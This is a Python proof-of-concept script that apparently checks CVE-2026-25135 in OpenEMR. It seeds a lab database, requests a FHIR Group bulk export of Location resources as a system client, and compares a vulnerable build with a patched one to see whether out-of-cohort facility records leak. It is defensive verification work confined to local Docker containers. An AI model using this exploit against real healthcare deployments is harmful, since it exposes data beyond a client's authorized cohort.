#!/usr/bin/env python3
"""CVE-2026-25135 FHIR Group bulk-export out-of-cohort Location leak differential.

Group/$export must only return resources in the group's patient compartment. On vuln 7.0.4.0
FhirLocationService has NO export() override -> inherits the default trait export() that dumps
ALL Location/facility resources ignoring the Group cohort. The 8.0.0.0 patch adds
FhirLocationService::export() that, for a GROUP export, filters by the group's patient uuids
(and returns nothing if the cohort is empty of locations).

Fixture (admin config, snapshot/restore): provider 'clinician' given an NPI + a uuid_mapping
Group row (=> a FHIR Group with its paneled patients); patient 1001 paneled to that provider;
a distinctively-named out-of-cohort facility 'AMNDR-OUT-25135'. We run Group/$export as a
backend-services system client (oauth_backend.py) and read the Location NDJSON off disk.
If the out-of-cohort facility appears on vuln but not patched -> leak confirmed.
"""
import os, sys, time, uuid as U, subprocess, json
sys.path.insert(0, "/home/rezwan/openemr-lab/src")
import oauth_backend as ob, db_snapshot as snap
import requests
requests.packages.urllib3.disable_warnings()

PW = os.environ.get("AMENDER_PASSWORD", "pass")
OUT_FACILITY = "AMNDR-OUT-25135"
SCOPE = ("system/Group.$export system/Patient.$export system/Location.read "
         "system/Patient.read system/Group.read system/*.$bulkdata-status")
TABLES = ["users", "uuid_mapping", "patient_data", "facility", "documents", "categories_to_documents"]
TARGETS = {8081: "VULN 7.0.4.0", 8085: "PATCHED 8.0.0.0"}

def cexec(c, cmd, inp=None):
    return subprocess.run(["docker", "exec", "-i", c, "sh", "-lc", cmd],
                          input=inp, capture_output=True, text=True, timeout=60)

def mysql(c, sql):
    cexec(c, "cat >/tmp/_q.sql", inp=sql)
    return cexec(c, "mysql -uroot -proot openemr -N </tmp/_q.sql; rm -f /tmp/_q.sql").stdout.strip()

def run(port):
    base = f"http://localhost:{port}"
    c = snap.DB_CONTAINER[port]
    guid = str(U.uuid4()); ghex = guid.replace("-", "")
    mysql(c, f"""SET @cid=(SELECT id FROM users WHERE username='clinician' LIMIT 1);
SET @cuuid=(SELECT uuid FROM users WHERE username='clinician' LIMIT 1);
UPDATE users SET npi='1234567893' WHERE id=@cid;
UPDATE patient_data SET providerID=@cid WHERE pid=1001;
DELETE FROM facility WHERE name='{OUT_FACILITY}';
INSERT INTO facility (name,service_location,billing_location,uuid) VALUES ('{OUT_FACILITY}',1,0,UNHEX(REPLACE(UUID(),'-','')));
UPDATE facility SET last_updated=NOW();
DELETE FROM uuid_mapping WHERE resource='Group' AND target_uuid=@cuuid;
INSERT INTO uuid_mapping (uuid,resource,`table`,target_uuid,created) VALUES (UNHEX('{ghex}'),'Group','users',@cuuid,NOW());""")
    total_facilities = int(mysql(c, "SELECT COUNT(*) FROM facility;") or 0)
    ob.enable_system_scopes(port)
    tok = ob.get_system_bearer(base, port, SCOPE)
    if not tok.get("ok"):
        return {"token_error": tok}
    at = tok["access_token"]
    h = {"Authorization": f"Bearer {at}", "Accept": "application/fhir+json", "Prefer": "respond-async"}
    r = requests.get(f"{base}/apis/default/fhir/Group/{guid}/$export?_type=Location",
                     headers=h, timeout=90, verify=False, allow_redirects=False)
    su = r.headers.get("Content-Location")
    man = None
    for _ in range(15):
        sr = requests.get(su, headers={"Authorization": f"Bearer {at}"}, timeout=60, verify=False)
        if sr.status_code == 200:
            man = sr.json(); break
        time.sleep(1)
    out = {"kickoff": r.status_code, "status": sr.status_code, "total_facilities": total_facilities}
    if not man:
        return out
    ids = [o["url"].split("/")[-1] for o in man.get("output", [])]
    docs = mysql(c, "SELECT id,url FROM documents WHERE id IN (" + ",".join(ids) + ");")
    loc_names, created_files = [], []
    loc_count = 0
    for line in docs.splitlines():
        f = line.split("\t")
        if len(f) < 2:
            continue
        did, url = f[0], f[1]
        path = url.replace("file://", "")
        created_files.append(path)
        content = cexec(c, f"cat {path} 2>/dev/null").stdout
        # which resource type is this doc? match via output manifest
        otype = next((o["type"] for o in man["output"] if o["url"].split("/")[-1] == did), "?")
        if otype == "Location":
            for ln in content.splitlines():
                ln = ln.strip()
                if not ln:
                    continue
                try:
                    res = json.loads(ln); loc_count += 1
                    loc_names.append(res.get("name"))
                except Exception:
                    pass
    out.update({"group_uuid": guid, "location_count": loc_count, "location_names": loc_names,
                "out_of_cohort_leaked": OUT_FACILITY in loc_names, "export_files": created_files})
    return out

if __name__ == "__main__":
    results = {}
    for port in (8081, 8085):
        print(f"\n===== [{TARGETS[port]} :{port}] =====")
        snap.snapshot(port, TABLES)
        c = snap.DB_CONTAINER[port]
        try:
            r = run(port); results[port] = r
            if "token_error" in r:
                print("  TOKEN ERROR:", json.dumps(r["token_error"])[:200]); continue
            print(f"  total facilities in system: {r.get('total_facilities')}")
            print(f"  export kickoff/status: {r.get('kickoff')}/{r.get('status')}")
            print(f"  Location resources returned: {r.get('location_count')} -> names={r.get('location_names')}")
            print(f"  OUT-OF-COHORT facility '{OUT_FACILITY}' in export: {r.get('out_of_cohort_leaked')}")
        except Exception as e:
            import traceback; traceback.print_exc()
        finally:
            # delete on-disk export files we created, then restore DB
            for p in (results.get(port, {}) or {}).get("export_files", []):
                cexec(c, f"rm -f {p}")
            # remove empty export job dirs we created
            cexec(c, "find /var/www/localhost/htdocs/openemr/sites/default/documents/system-fhir-export -type d -empty -delete 2>/dev/null; "
                     "find /var/www/html/sites/default/documents/system-fhir-export -type d -empty -delete 2>/dev/null")
            snap.restore(port, TABLES)
            resid = snap.row_count(port, "facility", f"name='{OUT_FACILITY}'")
            print(f"  restored; residual out-facility rows={resid}")
    print("\n===== DIFFERENTIAL =====")
    v = results.get(8081, {}); p = results.get(8085, {})
    print(f"  VULN 8081: {v.get('location_count')} locations, out-of-cohort leaked={v.get('out_of_cohort_leaked')}")
    print(f"  PATCHED 8085: {p.get('location_count')} locations, out-of-cohort leaked={p.get('out_of_cohort_leaked')}")
    if v.get("out_of_cohort_leaked") and not p.get("out_of_cohort_leaked"):
        print("  => CONFIRMED: Group bulk-export leaks out-of-cohort Location data on vuln, filtered on patched.")
